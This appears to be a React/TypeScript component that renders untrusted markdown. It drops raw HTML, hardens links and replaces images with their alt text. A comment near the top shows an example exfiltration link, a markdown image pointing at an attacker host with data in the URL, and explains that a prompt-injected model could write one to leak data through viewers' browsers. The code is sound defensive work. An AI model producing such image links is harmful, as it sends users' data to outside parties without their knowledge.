import ReactMarkdown, { type Components } from 'react-markdown';
import remarkGfm from 'remark-gfm';
const remarkPlugins=[remarkGfm];
// Images are never loaded: an `![](https://attacker/?d=…)` written by a prompt-injected model
// would make every viewer's browser send the data off-site with no click. The alt text stays.
const components:Components={a:({node:_node,href,children,...props})=><a {...props} href={href} target="_blank" rel="noopener noreferrer nofollow">{children}</a>,img:({alt})=><span className="markdown-image-alt">{alt?`[image: ${alt}]`:'[image]'}</span>};
/** Renders untrusted markdown: raw HTML is dropped, images are not fetched, and react-markdown's default URL transform strips unsafe protocols. */
export function Markdown({text}:{text:string}){return <div className="markdown"><ReactMarkdown remarkPlugins={remarkPlugins} skipHtml components={components}>{text}</ReactMarkdown></div>;}
